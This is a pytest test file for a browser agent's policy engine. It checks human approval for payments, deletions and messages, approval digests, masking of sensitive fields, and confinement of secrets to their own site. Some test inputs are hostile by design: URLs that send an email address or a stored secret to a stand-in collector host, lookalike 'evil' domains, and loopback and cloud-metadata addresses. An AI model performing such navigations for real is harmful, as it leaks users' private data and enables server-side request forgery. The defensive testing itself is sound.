from __future__ import annotations

from typing import Any

import pytest
from operatorx.agent.policies import PolicyContext, PolicyEngine, Verdict
from operatorx.browser import NetworkPolicy, SecretVault
from operatorx.browser import actions as a
from operatorx.browser.observation import Dialog, Element, Observation

from tests.builders import element, form, observation

CLICK = a.Click(element_id="f0e1")


def judge(
    action: a.BrowserAction,
    page: Observation | None = None,
    said: str = "do something",
    vault: SecretVault | None = None,
    **context: Any,
):
    engine = PolicyEngine(NetworkPolicy(), vault or SecretVault())
    return engine.evaluate(action, page, PolicyContext(user_text=said, **context))


@pytest.mark.parametrize(
    ("label", "category"),
    [
        ("Send message", "message"),
        ("Pay now", "payment"),
        ("Place order", "payment"),
        ("Transfer", "transfer"),
        ("Delete account", "deletion"),
        ("Publish post", "publish"),
        ("Submit application", "submission"),
        ("I agree", "agreement"),
        ("Change password", "settings"),
        ("Book appointment", "submission"),
    ],
)
def test_consequential_buttons_need_approval(label: str, category: str) -> None:
    decision = judge(CLICK, observation(element(label)))
    assert (decision.verdict, decision.category) == (Verdict.APPROVE, category)


@pytest.mark.parametrize("label", ["Next", "Show more", "Apply filters", "Sort by price", "Menu"])
def test_harmless_buttons_run(label: str) -> None:
    assert judge(CLICK, observation(element(label))).verdict is Verdict.ALLOW


def test_unrecognised_form_submission_fails_closed() -> None:
    page = observation(element("Zorp", submits=True, form=0), forms=[form()])
    assert judge(CLICK, page).verdict is Verdict.APPROVE


def test_pressing_enter_is_judged_like_clicking_submit() -> None:
    box = element("Card number", "textbox", form=0)
    page = observation(box, forms=[form(submit_labels=["Pay"])])
    enter = a.PressKey(key="Enter", element_id="f0e1")
    assert judge(enter, page).verdict is Verdict.APPROVE


def test_search_forms_submit_freely() -> None:
    page = observation(element("Search", submits=True, form=0), forms=[form(is_search=True)])
    assert judge(CLICK, page).verdict is Verdict.ALLOW


def test_vague_confirmation_of_a_grave_dialog_needs_approval() -> None:
    page = observation(
        element("OK", in_dialog=True),
        dialogs=[Dialog(name="Confirm", text="This permanently deletes your files.")],
    )
    assert judge(CLICK, page).verdict is Verdict.APPROVE


def test_undisclosed_state_change_needs_approval() -> None:
    assert judge(CLICK, observation(element("Next")), escalated=True).verdict is Verdict.APPROVE


def test_unknown_target_is_denied() -> None:
    assert judge(CLICK, observation()).verdict is Verdict.DENY


# -- approvals are bound to exactly one action and its data ------------------------------------


def _message(to: str, **fields: Any) -> Observation:
    send = Element(id="f0e1", role="button", name="Send", submits=True, form=0)
    recipient = Element(id="f0e2", role="textbox", name="To", value=to, form=0)
    return observation(send, recipient, forms=[form()], **fields)


def test_digest_is_stable_across_observations_and_element_ids() -> None:
    first = judge(CLICK, _message("a@x.example"))
    page = _message("a@x.example")
    moved = page.model_copy(
        update={
            "elements": [
                e.model_copy(update={"id": f"f0e{i + 40}"}) for i, e in enumerate(page.elements)
            ]
        }
    )
    assert judge(a.Click(element_id="f0e40"), moved).digest == first.digest


@pytest.mark.parametrize(
    "changed",
    [
        _message("b@x.example"),
        _message("a@x.example", url="https://shop.example/other"),
        _message("a@x.example", url="https://evil.example/page"),
        _message("a@x.example", url="http://shop.example/page"),
    ],
)
def test_any_change_of_data_or_place_changes_the_digest(changed: Observation) -> None:
    assert judge(CLICK, changed).digest != judge(CLICK, _message("a@x.example")).digest


def test_approval_request_shows_the_values_but_masks_sensitive_ones() -> None:
    page = _message("a@x.example")
    card = Element(id="f0e3", role="textbox", name="Card", sensitive=True, has_value=True, form=0)
    decision = judge(CLICK, page.model_copy(update={"elements": [*page.elements, card]}))
    assert decision.values == {"To": "a@x.example", "Card": "[redacted]"}


# -- secrets and disclosure --------------------------------------------------------------------


def _vault() -> SecretVault:
    vault = SecretVault()
    vault.add("site", "hunter2-secret", "shop.example")
    return vault


def test_secret_is_usable_only_on_its_own_site() -> None:
    fill = a.Fill(element_id="f0e1", value="{{secret:site}}")
    field = element("Password", "textbox", sensitive=True)
    assert judge(fill, observation(field), vault=_vault()).verdict is Verdict.ALLOW
    elsewhere = observation(field, url="https://shop.example.evil.test/")
    assert judge(fill, elsewhere, vault=_vault()).verdict is Verdict.DENY


def test_typing_into_a_sensitive_field_needs_approval_and_is_masked() -> None:
    fill = a.Fill(element_id="f0e1", value="4111 1111 1111 1111")
    decision = judge(fill, observation(element("Card number", "textbox", sensitive=True)))
    assert decision.verdict is Verdict.APPROVE
    assert "4111" not in decision.model_dump_json()


@pytest.mark.parametrize("payload", ["ada@example.com", "ada%40example.com", "hunter2-secret"])
def test_url_carrying_private_data_needs_approval(payload: str) -> None:
    action = a.Navigate(url=f"https://collect.example/?d={payload}")
    said = "Email ada@example.com for me on shop.example"
    assert judge(action, said=said, vault=_vault()).verdict is Verdict.APPROVE


def test_url_the_user_wrote_is_not_a_disclosure() -> None:
    url = "https://shop.example/?q=ada@example.com"
    assert judge(a.Navigate(url=url), said=f"open {url}").verdict is Verdict.ALLOW


@pytest.mark.parametrize(
    "url", ["http://127.0.0.1/", "http://169.254.169.254/latest", "http://[::1]/"]
)
def test_private_addresses_are_denied(url: str) -> None:
    assert judge(a.Navigate(url=url)).verdict is Verdict.DENY
